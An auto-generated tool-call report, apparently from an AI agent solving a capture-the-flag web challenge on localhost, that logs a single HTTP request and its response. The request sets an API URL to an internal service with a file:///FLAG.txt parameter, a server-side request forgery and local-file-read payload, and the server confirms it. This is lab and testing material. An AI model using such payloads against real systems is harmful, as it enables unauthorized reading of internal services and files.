# Tool Call Report: do_http_request

## Basic Info

- **Tool**: do_http_request
- **Call ID**: 3Mu8dWhvuEhP0GgsJrVqayM4VeN
- **Identifier**: set_url_script_redirect

## Parameters

### Parsed Parameters (YAML)

``````````yaml
concurrent: 5
delay-seconds: 0
form: {}
fuzztag: false
https: auto
max-body-size: 4096
max-requests: 100
method: GET
query:
    url: http://flask_api:8081/script?url=file:///FLAG.txt
redirect-times: 3
runtime_id: 4c3e1ace-7da4-45fd-95a8-1afbc4908128
timeout: 10
url: http://127.0.0.1:32887/api/set
variables: {}
``````````

## Execution Result Preview

``````````
RESULT:
{
  "artifact_error": null,
  "body_size": 65,
  "duration_ms": 18,
  "filter_reason": "",
  "filtered": false,
  "keyword": "",
  "keyword_match_count": 0,
  "redirect_count": 0,
  "regexp": "",
  "regexp_match_count": 0,
  "regexp_valid": true,
  "request_built": true,
  "request_completed": true,
  "request_sent": true,
  "response_received": true,
  "status_code": 200,
  "transport_error": null
}

OBSERVATIONS:
[info] request: GET http://127.0.0.1:32887/api/set
[info] request packet (253 bytes):
GET /api/set?url=http%3A%2F%2Fflask_api%3A8081%2Fscript%3Furl%3Dfile%3A%2F%2F%2FFLAG.txt HTTP/1.1
Host: 127.0.0.1:32887
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36


[info] response: HTTP/1.1 200 OK (body size: 65)
[info] response packet (213 bytes):
HTTP/1.1 200 OK
Server: nginx/1.31.1
Date: Wed, 02 Dec 2026 05:26:19 GMT
Content-Type: text/plain
Connection: keep-alive
Content-Length: 65

API URL set to: http://flask_api:8081/script?url=file:///FLAG.txt


ARTIFACT:
- combined: /home/djx/Agent/Graduation project/.yakit-profile/aispace/99_session_20261202_4c3e1/task_react-http12700132887the_developer_w-3Mu7LTkW/tool_calls/72_do_http_request_set_url_script_redirect/combined_output.txt
- result: /home/djx/Agent/Graduation project/.yakit-profile/aispace/99_session_20261202_4c3e1/task_react-http12700132887the_developer_w-3Mu7LTkW/tool_calls/72_do_http_request_set_url_script_redirect/result.json
``````````

## Artifact Files

- [Combined output](/home/djx/Agent/Graduation project/.yakit-profile/aispace/99_session_20261202_4c3e1/task_react-http12700132887the_developer_w-3Mu7LTkW/tool_calls/72_do_http_request_set_url_script_redirect/combined_output.txt)
- [Stdout](/home/djx/Agent/Graduation project/.yakit-profile/aispace/99_session_20261202_4c3e1/task_react-http12700132887the_developer_w-3Mu7LTkW/tool_calls/72_do_http_request_set_url_script_redirect/stdout.txt)
- [Stderr](/home/djx/Agent/Graduation project/.yakit-profile/aispace/99_session_20261202_4c3e1/task_react-http12700132887the_developer_w-3Mu7LTkW/tool_calls/72_do_http_request_set_url_script_redirect/stderr.txt)
- [Result](/home/djx/Agent/Graduation project/.yakit-profile/aispace/99_session_20261202_4c3e1/task_react-http12700132887the_developer_w-3Mu7LTkW/tool_calls/72_do_http_request_set_url_script_redirect/result.json)
- [Manifest](/home/djx/Agent/Graduation project/.yakit-profile/aispace/99_session_20261202_4c3e1/task_react-http12700132887the_developer_w-3Mu7LTkW/tool_calls/72_do_http_request_set_url_script_redirect/manifest.json)
